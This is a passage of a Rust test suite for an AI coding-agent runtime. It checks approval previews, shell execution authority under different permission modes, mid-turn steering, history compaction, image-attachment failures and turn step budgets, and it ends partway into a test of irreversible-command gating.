    let events = drain(&mut rx).await;
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "no human prompt for an impossible grant: {events:?}"
    );
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::ToolCallFinished { result, .. }
                if result.tool_name == "request_write_root"
                    && result.status == ToolResultStatus::Error
                    && result.content.text().contains("cannot resolve")
        )),
        "the model gets the precise reason: {events:?}"
    );
    assert_eq!(policy.granted_roots().len(), 1, "nothing granted");
}

/// The `approval_preview` glue: the boundary-bearing runtime must hand the
/// panel a real preview built from the call's own arguments, and only for
/// call shapes that have one. All three collapses survived the sweep —
/// `None` (the human approves a write they never saw), `Some("")` and
/// `Some("xyzzy")` (a preview unrelated to the call) — because every
/// preview test exercised `build_approval_preview` directly, never the
/// method the runtime actually consults.
#[tokio::test]
async fn approval_preview_renders_through_the_live_boundary() {
    let workspace = tempfile::tempdir().unwrap();
    let policy =
        crate::workspace_policy::WorkspacePolicy::new(workspace.path().to_path_buf()).unwrap();
    let boundaryless = AgentRuntime::new(ScriptedClient::new(vec![]), ToolRegistry::default());
    let runtime = AgentRuntime::new(ScriptedClient::new(vec![]), ToolRegistry::default())
        .with_boundary(Some(policy));

    let write = crate::tool::ToolCall {
        id: "c1".to_string(),
        name: "write_file".to_string(),
        arguments: serde_json::json!({
            "path": "notes.txt",
            "content": "PREVIEW_TOKEN_a1b2\n",
        }),
    };
    let preview = runtime
        .approval_preview(&write)
        .expect("a write_file against the live boundary must carry a preview");
    assert!(
        preview.contains("PREVIEW_TOKEN_a1b2"),
        "the preview must show the call's own content, got: {preview}"
    );

    // No preview-able shape → no preview; the glue must not invent one.
    let shell = crate::tool::ToolCall {
        id: "c2".to_string(),
        name: "shell".to_string(),
        arguments: serde_json::json!({"command": "true"}),
    };
    assert_eq!(runtime.approval_preview(&shell), None);
    // And with no boundary there is nothing to resolve against.
    assert_eq!(boundaryless.approval_preview(&write), None);
}

/// `Error` is terminal for the turn, and consumers act on the first one (the
/// TUI stops observing, headless stops the run). A provider that follows one
/// in-band error frame with another must therefore produce exactly one
/// `Error`: the loop stops reading at the first instead of relaying the rest.
#[tokio::test]
async fn a_second_in_band_error_frame_does_not_emit_a_second_terminal_error() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "partial".to_string(),
        },
        AgentEvent::Error {
            message: "first".to_string(),
        },
        AgentEvent::Error {
            message: "second".to_string(),
        },
        AgentEvent::TextDelta {
            text: "never relayed".to_string(),
        },
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    let errors: Vec<&str> = events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::Error { message, .. } => Some(message.as_str()),
            _ => None,
        })
        .collect();
    assert_eq!(
        errors,
        vec!["first"],
        "one terminal Error, the first: {events:?}"
    );
    assert!(
        !events.iter().any(|event| matches!(
            event,
            RuntimeEvent::AssistantDelta { text, .. } if text == "never relayed"
        )),
        "nothing after the error frame is relayed: {events:?}"
    );
    // The partial text before the error survives, as for a single error.
    let messages = runtime.session_messages().await;
    assert_eq!(messages[1].content.text(), "partial");
}

/// A tool named `shell` that records who let it run, in place of the real one.
#[derive(Debug, Clone, Copy)]
struct AuthorityProbeTool;

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct AuthorityProbeParams {
    command: String,
}

#[async_trait::async_trait]
impl Tool for AuthorityProbeTool {
    type Params = AuthorityProbeParams;

    fn name(&self) -> &str {
        "shell"
    }

    fn description(&self) -> &str {
        "Records the run authority."
    }

    async fn run(
        &self,
        params: AuthorityProbeParams,
        cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        Ok(crate::tool::ToolOutput::text(format!(
            "{}: {:?}",
            params.command,
            cx.authority()
        )))
    }
}

fn shell_script(id: &str, command: &str) -> Vec<AgentEvent> {
    vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta(id, "shell", &format!(r#"{{"command":"{command}"}}"#)),
        },
        AgentEvent::finish("tool_calls"),
    ]
}

fn done_script() -> Vec<AgentEvent> {
    vec![
        AgentEvent::TextDelta {
            text: "done".to_string(),
        },
        AgentEvent::finish("stop"),
    ]
}

fn finished_contents(events: &[RuntimeEvent]) -> Vec<String> {
    events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::ToolCallFinished { result, .. } => Some(result.content.text()),
            _ => None,
        })
        .collect()
}

/// The executor is told WHO let a shell call run, and the answer follows the
/// layer that resolved it: a trust-list `Allow` and a remembered session
/// identity are the policy's own parse (`Parse` — the command runs as that
/// parse's argv, no shell), a human's approval is text (`Approved` — the
/// shell runs what the human read). Without this wiring every unattended
/// run would still go through `sh -c`, and the whole class of "the shell
/// rewrote what the gate judged" would be back.
#[tokio::test]
async fn execution_authority_follows_who_resolved_the_prompt() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};

    // Default mode: trusted → Parse; human "a" → Approved; the remembered
    // identity on the next call → Parse.
    // `cargo build`, not `echo hi`, and `cargo clippy --version`/`--help`, not
    // `exit 4`/`exit 5`: this test asserts the AUTHORITY wiring, not which words
    // are trusted, and it is not `cfg`-gated — so every example has to behave the
    // same on every platform. `echo` is a `cmd` builtin on Windows and therefore
    // not in the default trust list there (see `ExecPolicy::default`), which
    // turned the trusted example into an approval prompt; `exit` is likewise a
    // `cmd` builtin, so a remembered `exit` identity cannot run as argv on
    // Windows (`command_runnable_unattended` refuses it) and would keep
    // prompting instead of reaching the `Parse` assertion. `cargo clippy` is not
    // trusted (so it prompts for the human approval) and its program word is
    // `cargo`, a real executable on every host.
    let client = ScriptedClient::new(vec![
        shell_script("call_1", "cargo build"),
        shell_script("call_2", "cargo clippy --version"),
        shell_script("call_3", "cargo clippy --help"),
        done_script(),
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(AuthorityProbeTool).unwrap();
    let runtime = AgentRuntime::new(client, registry);
    let mut rx = runtime.submit_user("go").await;
    let first = drain(&mut rx).await;
    assert_eq!(finished_contents(&first), ["cargo build: Parse"]);
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let rest = drain(&mut rx).await;
    assert_eq!(
        finished_contents(&rest),
        [
            "cargo clippy --version: Approved",
            "cargo clippy --help: Parse",
        ],
        "the human's text approval is `Approved`; the identity it left behind runs the next \
         call on the policy's parse"
    );

    // AcceptEdits: the fs-edit allowance is a parse → Parse — for a program the
    // executor can actually run as argv. `mkdir` is a `cmd` builtin on Windows
    // and resolves to no executable there unless Git's `usr/bin` is on PATH, in
    // which case the call must keep prompting (`command_runnable_unattended`)
    // instead of taking a `Parse` that would then fail to spawn.
    let client = ScriptedClient::new(vec![shell_script("call_1", "mkdir sub"), done_script()]);
    let mut registry = ToolRegistry::default();
    registry.register(AuthorityProbeTool).unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));
    let mut rx = runtime.submit_user("go").await;
    let events = drain(&mut rx).await;
    if crate::sandbox::program_runs_as_argv("mkdir") {
        assert_eq!(finished_contents(&events), ["mkdir sub: Parse"]);
    } else {
        assert!(
            events
                .iter()
                .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. })),
            "an unrunnable program word must keep prompting, not auto-approve"
        );
        assert!(
            finished_contents(&events).is_empty(),
            "nothing may run before a human answers"
        );
    }

    // Yolo waves the text through without reading it → Approved (the shell
    // runs it, as before: nobody parsed anything).
    let client = ScriptedClient::new(vec![
        shell_script("call_1", "python deploy.py"),
        done_script(),
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(AuthorityProbeTool).unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));
    let mut rx = runtime.submit_user("go").await;
    let events = drain(&mut rx).await;
    assert_eq!(finished_contents(&events), ["python deploy.py: Approved"]);
}

/// Blocks until the test releases it, so a steer can be issued while the tool —
/// and with it the turn — is genuinely in flight. The turn's next model request
/// only happens after `run` returns, which is exactly the tool-batch boundary
/// mid-turn steering injects at.
#[derive(Debug)]
struct BlockingEchoTool {
    started: Arc<tokio::sync::Notify>,
    release: Arc<tokio::sync::Notify>,
}

#[derive(Debug, serde::Deserialize, schemars::JsonSchema)]
struct BlockingEchoParams {
    message: Option<String>,
}

#[async_trait::async_trait]
impl Tool for BlockingEchoTool {
    type Params = BlockingEchoParams;

    // The exact whitelisted read-only name, so the policy auto-approves the
    // call: the turn must reach the batch boundary without parking on an
    // approval panel nobody is there to answer.
    fn name(&self) -> &str {
        AutoEchoTool::NAME
    }

    fn description(&self) -> &str {
        "Echoes a message once the test releases it."
    }

    async fn run(
        &self,
        params: BlockingEchoParams,
        _cx: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        self.started.notify_one();
        self.release.notified().await;
        Ok(crate::tool::ToolOutput::text(format!(
            "read_file: {}",
            params.message.unwrap_or_default()
        )))
    }
}

/// A prompt typed mid-turn is injected at the next tool-batch boundary — not
/// queued behind the whole turn, and not appended after it.
#[tokio::test]
async fn a_steered_prompt_is_injected_at_the_next_tool_boundary() {
    let started = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());

    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", AutoEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let mut registry = ToolRegistry::with_mock_tools();
    registry
        .register(BlockingEchoTool {
            started: Arc::clone(&started),
            release: Arc::clone(&release),
        })
        .unwrap();
    let workspace = tempfile::tempdir().unwrap();
    let runtime = AgentRuntime::with_new_session(
        client,
        registry,
        "system",
        workspace.path(),
        &AgentConfig::builtin(),
    )
    .unwrap()
    .with_checkpoints(workspace.path(), &mut Vec::new());
    let session_id = runtime.session_id().await.unwrap();

    let mut rx = runtime.submit_user("please echo").await;
    started.notified().await;
    // The tool is running, so the turn is genuinely mid-flight — the window a
    // user types into.
    assert!(
        runtime.steer("skip the echo").await,
        "a live turn must accept a steer"
    );
    release.notify_one();

    let events = drain(&mut rx).await;

    let injected = events
        .iter()
        .position(|event| {
            matches!(
                event,
                RuntimeEvent::UserMessageInjected { text, .. } if text == "skip the echo"
            )
        })
        .expect("the injected prompt must be announced on the turn's own stream");

    // At the batch boundary: after the tool's result landed, before the model's
    // next request answered. That ordering is the whole feature — an injection
    // that arrived after the answer would be the turn-end fallback instead.
    let tool_result = events
        .iter()
        .position(|event| matches!(event, RuntimeEvent::ToolCallFinished { .. }))
        .expect("the tool must have finished");
    let next_answer = events
        .iter()
        .position(|event| matches!(event, RuntimeEvent::AssistantDelta { .. }))
        .expect("the model must answer after the batch");
    assert!(tool_result < injected, "{events:?}");
    assert!(injected < next_answer, "{events:?}");

    // And it is in the session before that request is built, which is what makes
    // the request carry it.
    let messages = runtime.session_messages().await;
    assert!(
        messages.iter().any(|message| {
            matches!(message.role, crate::message::Role::User)
                && message.content.text() == "skip the echo"
        }),
        "the steered prompt must be in the wire: {messages:?}"
    );
    runtime.shutdown().await;
    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.turns.len(), 1, "steering belongs to the active turn");
    let turn_id = &record.turns[0].id;
    let entries: Vec<_> = record
        .entries
        .iter()
        .filter(|entry| {
            matches!(
                entry.kind,
                crate::session_entry::EntryKind::User { .. }
                    | crate::session_entry::EntryKind::Assistant { .. }
            )
        })
        .collect();
    assert_eq!(entries.len(), 4);
    assert!(
        entries
            .iter()
            .all(|entry| entry.turn_id.as_ref() == Some(turn_id))
    );
    assert_eq!(&record.checkpoints[0].turn_id, turn_id);
    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(Vec::new()),
        ToolRegistry::default(),
        record,
        store,
        AgentConfig::builtin(),
    );
    assert_eq!(resumed.session_messages().await, messages);
}

/// Serves ordinary text turns, except that the `refuse_at_call`-th request is
/// rejected with `refusal_message` — the only way to drive the context-overflow
/// rescue without building a genuinely oversized context. Records each
/// request's message count, which is how a test proves the retry really did
/// carry less.
#[derive(Clone)]
struct RefusingClient {
    inner: Arc<RefusingInner>,
}

struct RefusingInner {
    refuse_at_call: usize,
    refusal_message: String,
    refusal_status: u16,
    requests: Mutex<Vec<Vec<crate::Message>>>,
}

impl RefusingClient {
    fn new(refuse_at_call: usize, refusal_status: u16, refusal_message: &str) -> Self {
        Self {
            inner: Arc::new(RefusingInner {
                refuse_at_call,
                refusal_message: refusal_message.to_string(),
                refusal_status,
                requests: Mutex::new(Vec::new()),
            }),
        }
    }

    fn calls(&self) -> usize {
        self.inner.requests.lock().unwrap().len()
    }

    fn requests(&self) -> Vec<Vec<crate::Message>> {
        self.inner.requests.lock().unwrap().clone()
    }
}

#[async_trait::async_trait]
impl LlmClient for RefusingClient {
    fn provider_name(&self) -> &'static str {
        "refusing"
    }

    fn model(&self) -> &str {
        "refusing"
    }

    async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
        let call = {
            let mut requests = self.inner.requests.lock().unwrap();
            requests.push(request.messages);
            requests.len()
        };
        if call == self.inner.refuse_at_call {
            return Err(AgentError::Api {
                status: reqwest::StatusCode::from_u16(self.inner.refusal_status).unwrap(),
                message: self.inner.refusal_message.clone(),
            });
        }
        let text = format!("reply {call}");
        let stream = try_stream! {
            yield AgentEvent::TextDelta { text };
            yield AgentEvent::finish("stop");
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

#[tokio::test]
async fn provider_context_refusal_is_reported_without_rewriting_history_or_retrying() {
    let body =
        r#"{"error":{"message":"context length exceeded","code":"context_length_exceeded"}}"#;
    let client = RefusingClient::new(4, 400, body);
    let runtime = AgentRuntime::new(client.clone(), ToolRegistry::default());
    for prompt in ["one", "two", "three"] {
        let mut rx = runtime.submit_user(prompt).await;
        drain(&mut rx).await;
    }
    let history = runtime.session_messages().await;
    let mut rx = runtime.submit_user("four").await;
    let events = drain(&mut rx).await;

    assert!(
        matches!(events.last(), Some(RuntimeEvent::Error { kind: RuntimeFailureKind::Submission, message, .. })
        if message.contains("400") && message.contains(body))
    );
    assert_eq!(runtime.session_messages().await, history);
    assert_eq!(client.calls(), 4);
}

#[tokio::test]
async fn rejected_draft_budget_leaves_room_for_new_history_and_resume() {
    use crate::session_store::{DRAFT_STORAGE_BUDGET_BYTES, MAX_RETAINED_DRAFTS};
    let workspace = tempfile::tempdir().unwrap();
    let refused = vec![AgentEvent::Error {
        message: "provider refused".into(),
    }];
    let mut scripts = vec![ok_turn()];
    scripts.extend(std::iter::repeat_n(refused, MAX_RETAINED_DRAFTS + 3));
    scripts.push(ok_turn());
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(scripts),
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &AgentConfig::builtin(),
    )
    .unwrap();
    drain(&mut runtime.submit_user("the accepted exchange").await).await;
    for index in 0..MAX_RETAINED_DRAFTS + 2 {
        drain(&mut runtime.submit_user(format!("rejected {index}")).await).await;
    }
    let drafts = runtime.unsent_messages().await;
    assert_eq!(drafts.len(), MAX_RETAINED_DRAFTS);
    let crate::EntryKind::User { content } = &drafts.last().unwrap().kind else {
        panic!("expected user draft");
    };
    assert_eq!(content.text(), "rejected 2");
    assert_eq!(
        compact(&runtime, None).await,
        CompactNowOutcome::NothingToFold
    );

    let oversized = "x".repeat(DRAFT_STORAGE_BUDGET_BYTES as usize);
    let events = drain(&mut runtime.submit_user(oversized).await).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::Error { kind: RuntimeFailureKind::Execution, message, .. })
        if message.contains("provider refused") && message.contains("/retry"))
    );
    assert_eq!(runtime.unsent_messages().await.len(), MAX_RETAINED_DRAFTS);
    let events = drain(&mut runtime.submit_user("continue").await).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert!(runtime.flush_session().await.is_none());
    let store = crate::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let saved = store.load(&runtime.session_id().await.unwrap()).unwrap();
    assert_eq!(saved.turns.len(), MAX_RETAINED_DRAFTS + 2);
    assert_eq!(
        saved
            .entries
            .iter()
            .filter(|entry| entry.unsent.is_some())
            .count(),
        MAX_RETAINED_DRAFTS
    );
    assert_eq!(
        Session::from_entries(saved.entries)
            .wire_messages()
            .iter()
            .filter(|message| message.role == crate::Role::User)
            .map(|message| message.content.text())
            .collect::<Vec<_>>(),
        ["the accepted exchange", "continue"]
    );
    runtime.shutdown().await;
}

/// `/compact`'s runtime half: fold now, and answer honestly when there is
/// nothing to fold.
#[tokio::test]
async fn compact_now_folds_history_and_reports_a_short_one_as_a_no_op() {
    let workspace = tempfile::tempdir().unwrap();
    // Long enough that the excerpt (a 160-char cap) is a real reduction. Short
    // messages are the case where folding does NOT shrink anything — see
    // `compacting_only_short_messages_reports_a_context_that_grew`.
    let prompt = |tag: &str| format!("{tag}: {}", "detail ".repeat(120));
    let reply = |text: &str| {
        vec![
            AgentEvent::TextDelta {
                text: text.to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    let client = ScriptedClient::new(vec![
        reply("one"),
        reply("two"),
        reply("three"),
        reply("the handover"),
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    // A transcript too short to archive answers so, rather than pretending.
    assert_eq!(
        compact(&runtime, None).await,
        CompactNowOutcome::NothingToFold,
        "a fresh session has nothing worth folding"
    );

    for tag in ["one", "two", "three"] {
        let mut rx = runtime.submit_user(prompt(tag)).await;
        drain(&mut rx).await;
    }

    let report = folded(compact(&runtime, None).await);
    assert!(report.archived_entries > 0);
    assert!(
        !report.summary.is_empty(),
        "the caller renders this text, so it cannot be empty"
    );
    // The measurement the cell reports has to move in the helpful direction on
    // a history like this one, or showing it would be noise.
    assert!(
        report.tokens_after < report.tokens_before,
        "folding long messages must shrink the context: {report:?}"
    );

    // The second call has nothing left to do: the only entry in the archivable
    // range is the summary the first call just wrote, and folding that would
    // report work on every call while the context never actually shrinks.
    assert_eq!(
        compact(&runtime, None).await,
        CompactNowOutcome::NothingToFold
    );
}

/// `/compact` with a fresh, never-fired token.
async fn compact(runtime: &AgentRuntime, focus: Option<&str>) -> CompactNowOutcome {
    runtime
        .compact_now(focus, &tokio_util::sync::CancellationToken::new())
        .await
}

/// The report of a compaction that folded, or a panic naming what came back.
fn folded(outcome: CompactNowOutcome) -> CompactionReport {
    match outcome {
        CompactNowOutcome::Folded(report) => report,
        other => panic!("expected a fold, got {other:?}"),
    }
}

/// Folding is NOT automatically a win, and `archived_entries > 0` cannot say
/// whether it was one.
///
/// A handover has sections and headings, so on a history whose messages are
/// all short the summary can come out *longer* than what it replaced. That is
/// the shape a plain chat session has — and the exact case where a user
/// reaches for `/compact` and then cannot tell whether it did anything. The
/// report carries both numbers so the UI can say so.
#[tokio::test]
async fn compacting_only_short_messages_reports_a_context_that_grew() {
    let workspace = tempfile::tempdir().unwrap();
    // Deliberately tiny: `one`, `two`, `three` are short enough that the
    // excerpt label outweighs them.
    let reply = |text: &str| {
        vec![
            AgentEvent::TextDelta {
                text: text.to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    let handover = format!(
        "# 会话交接摘要 / Session handover\n## 已完成 / Done so far\n{}",
        "- the user said one, two and three\n".repeat(8)
    );
    let client = ScriptedClient::new(vec![reply("a"), reply("b"), reply("c"), reply(&handover)]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    for tag in ["one", "two", "three"] {
        let mut rx = runtime.submit_user(tag).await;
        drain(&mut rx).await;
    }

    let report = folded(compact(&runtime, None).await);
    assert!(report.archived_entries > 0);
    assert!(
        report.tokens_after > report.tokens_before,
        "the inversion this test exists to pin: {report:?}"
    );
}

#[tokio::test]
async fn unreadable_attachment_is_reported_on_its_turn_without_sending_partial_input() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = dir.path().canonicalize().unwrap();
    let image = workspace.join("shot.png");
    std::fs::write(&image, b"GIF89a-good").unwrap();
    let client = RefusingClient::new(usize::MAX, 413, "unused");
    let runtime = AgentRuntime::with_new_session(
        client.clone(),
        ToolRegistry::default(),
        "system",
        &workspace,
        &AgentConfig::builtin(),
    )
    .unwrap();
    let mut turn = runtime
        .start_turn(UserTurn::with_images(
            "attach two files",
            vec![image, workspace.join("missing.png")],
        ))
        .await;
    let id = turn.id().clone();
    while let Some(event) = turn.recv().await {
        if let RuntimeEvent::Error {
            kind,
            turn_id,
            message,
            ..
        } = event
        {
            assert_eq!(kind, RuntimeFailureKind::Submission);
            assert_eq!(turn_id, Some(id.clone()));
            assert!(message.contains("missing.png"));
        }
    }
    assert_eq!(turn.outcome().unwrap().reason, FinishReason::Failed);
    assert!(runtime.is_idle());
    assert!(client.requests().is_empty());
    let drafts = runtime.unsent_messages().await;
    assert_eq!(drafts.len(), 1);
    assert_eq!(drafts[0].turn_id.as_ref(), Some(&id));
    let crate::EntryKind::User { content } = &drafts[0].kind else {
        panic!("expected user draft")
    };
    assert_eq!(content.image_count(), 1);
    let mut next = runtime.start_turn("continue").await;
    while next.recv().await.is_some() {}
    assert_eq!(next.outcome().unwrap().reason, FinishReason::Completed);
    assert!(client.requests()[0].iter().all(|message| {
        message.content.text() != "attach two files" && !message.content.has_images()
    }));
}

#[tokio::test]
async fn rejected_images_are_saved_for_editing_without_being_replayed() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = dir.path().canonicalize().unwrap();
    let image = workspace.join("shot.png");
    let png = [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 1];
    std::fs::write(&image, png).unwrap();
    let body = r#"{"error":{"message":"the provider rejected these images"}}"#;
    let client = RefusingClient::new(2, 413, body);
    let config = AgentConfig {
        model: DEEPSEEK_V4_PRO.to_string(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_new_session(
        client.clone(),
        ToolRegistry::default(),
        "system",
        &workspace,
        &config,
    )
    .unwrap();
    let mut rx = runtime.submit_user("first").await;
    drain(&mut rx).await;

    let mut turn = runtime
        .start_turn(UserTurn::with_images(
            "look at this",
            vec![image.clone(); 6],
        ))
        .await;
    let mut failure = None;
    while let Some(event) = turn.recv().await {
        if let RuntimeEvent::Error { kind, message, .. } = event {
            failure = Some((kind, message));
        }
    }
    assert!(
        matches!(failure, Some((RuntimeFailureKind::Submission, message))
        if message.contains("413") && message.contains(body))
    );
    assert!(runtime.is_idle());
    assert_eq!(
        client.requests()[1].last().unwrap().content.image_count(),
        6
    );

    let mut next = runtime.start_turn("plain text after failure").await;
    while next.recv().await.is_some() {}
    assert_eq!(next.outcome().unwrap().reason, FinishReason::Completed);
    assert_eq!(
        client.requests()[2]
            .iter()
            .filter(|message| message.role == crate::Role::User)
            .map(|message| message.content.text())
            .collect::<Vec<_>>(),
        ["first", "plain text after failure"]
    );

    let session_id = runtime.session_id().await.unwrap();
    assert!(runtime.flush_session().await.is_none());
    runtime.shutdown().await;
    std::fs::remove_file(image).unwrap();
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let record = store.load(&session_id).unwrap();
    let resumed = AgentRuntime::from_session_record(
        client.clone(),
        ToolRegistry::default(),
        record,
        store,
        config,
    );
    let drafts = resumed.unsent_messages().await;
    assert_eq!(drafts.len(), 1);
    let crate::EntryKind::User { content } = &drafts[0].kind else {
        panic!("expected user draft")
    };
    assert_eq!(content.text(), "look at this");
    assert_eq!(content.image_count(), 6);
    let attachment = content.images().next().unwrap();
    assert_eq!(attachment.read().unwrap(), png);

    let mut rx = resumed.submit_user("plain text after resume").await;
    assert!(matches!(
        drain(&mut rx).await.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert!(
        client.requests()[3]
            .iter()
            .all(|message| !message.content.has_images())
    );
    let mut rx = resumed
        .submit_user(UserTurn::with_labeled_images(
            "edited draft",
            vec![(crate::UserImage::Saved(attachment.clone()), String::new())],
        ))
        .await;
    assert!(matches!(
        drain(&mut rx).await.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert_eq!(
        client.requests()[4].last().unwrap().content.image_count(),
        1
    );
}

#[tokio::test]
async fn the_same_image_turn_is_accepted_on_flash() {
    let dir = tempfile::tempdir().unwrap();
    let image = dir.path().join("shot.png");
    std::fs::write(&image, [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 1]).unwrap();

    let client = ScriptedClient::new(vec![vec![AgentEvent::finish("stop")]]);
    let config = AgentConfig {
        model: DEEPSEEK_FLASH.to_string(),
        ..AgentConfig::builtin()
    };
    let runtime =
        AgentRuntime::with_system_prompt(client, ToolRegistry::default(), "system", config, false)
            .with_image_workspace(dir.path().canonicalize().unwrap());

    let mut rx = runtime
        .submit_user(UserTurn::with_images("look at this", vec![image]))
        .await;
    let events = drain(&mut rx).await;

    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. })),
        "Flash accepts images, so the turn must run: {events:?}"
    );
    assert!(
        events.iter().any(|event| matches!(event,
            RuntimeEvent::ImageRequestPrepared { model, images, .. }
                if model == DEEPSEEK_FLASH && images.len() == 1 && images[0].included
        )),
        "admitted image must be present in the prepared Flash request: {events:?}"
    );
}

/// The soft end of the budget, end to end: past four fifths of the cap the model
/// is asked to converge and hand over, and the turn is still allowed to finish.
/// Before this the only signal was the hard stop, which cannot ask for anything.
#[tokio::test]
async fn a_turn_past_four_fifths_of_its_budget_is_asked_to_hand_over() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};

    // Four requests: three tool rounds then a final answer. The notice is due at
    // step 3 (four fifths of 4), which is exactly one round before the end, so
    // the test also pins that the warning itself does not end the turn.
    let config = crate::config::AgentConfig {
        turn_steps: 4,
        ..Default::default()
    };

    let mut scripts: Vec<Vec<AgentEvent>> = (0..3)
        .map(|index| {
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta(
                        &format!("call_{index}"),
                        MockEchoTool::NAME,
                        r#"{"message":"hi"}"#,
                    ),
                },
                AgentEvent::finish("tool_calls"),
            ]
        })
        .collect();
    scripts.push(vec![
        AgentEvent::TextDelta {
            text: "handing over".to_string(),
        },
        AgentEvent::finish("stop"),
    ]);

    let runtime = AgentRuntime::with_system_prompt(
        ScriptedClient::new(scripts),
        ToolRegistry::with_mock_tools(),
        "",
        config,
        false,
    )
    .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("work").await;
    let events = drain(&mut rx).await;

    // The notice reaches the MODEL as a System entry, not as a user turn: a user
    // turn here would become the newest user message and pull compaction's task
    // anchor off the real request. So it must be in the session as a System
    // message naming the budget…
    let messages = runtime.session_messages().await;
    assert!(
        messages.iter().any(|message| {
            message.role == crate::message::Role::System && message.content.text().contains("3/4")
        }),
        "the budget notice must reach the model as a System message: {messages:?}"
    );
    // …and it must NOT be delivered as a user-injection event, which the TUI
    // renders as the user's own message and which retires a pending user steer.
    assert!(
        !events.iter().any(|event| matches!(
            event,
            RuntimeEvent::UserMessageInjected { text, .. } if text.contains("3/4")
        )),
        "the runtime nudge must not masquerade as a user message: {events:?}"
    );
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. })),
        "the soft end is a warning, not a stop: {events:?}"
    );
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::TurnFinished { .. })),
        "the turn still finishes on the model's own terms"
    );
}

/// …and the hard end still stops, so raising the cap did not remove the backstop.
#[tokio::test]
async fn the_hard_end_of_the_budget_still_stops_the_turn() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};

    let config = crate::config::AgentConfig {
        turn_steps: 2,
        ..Default::default()
    };

    // Three tool rounds against a budget of two: the third iteration is over it.
    let scripts: Vec<Vec<AgentEvent>> = (0..3)
        .map(|index| {
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta(
                        &format!("call_{index}"),
                        MockEchoTool::NAME,
                        r#"{"message":"hi"}"#,
                    ),
                },
                AgentEvent::finish("tool_calls"),
            ]
        })
        .collect();

    let runtime = AgentRuntime::with_system_prompt(
        ScriptedClient::new(scripts),
        ToolRegistry::with_mock_tools(),
        "",
        config,
        false,
    )
    .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("work").await;
    let events = drain(&mut rx).await;

    let error = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::Error { message, .. } => Some(message.clone()),
            _ => None,
        })
        .expect("exceeding the cap must stop the turn");
    assert!(
        error.contains("2"),
        "the stop names the ceiling that was hit: {error}"
    );
}

/// Yolo auto-approves everything that REACHES it, and the irreversible floor's
/// whole claim is that an unauthorized irreversible command does not reach it.
/// Same shape as the root-grant test above: the strongest automatic path there is
/// must still leave a human decision.
#[tokio::test]
async fn yolo_mode_still_parks_an_irreversible_command() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};

    let workspace = tempfile::tempdir().unwrap();
    let (registry, _jobs) = crate::shell_tools::shell_tool_registry(workspace.path()).unwrap();
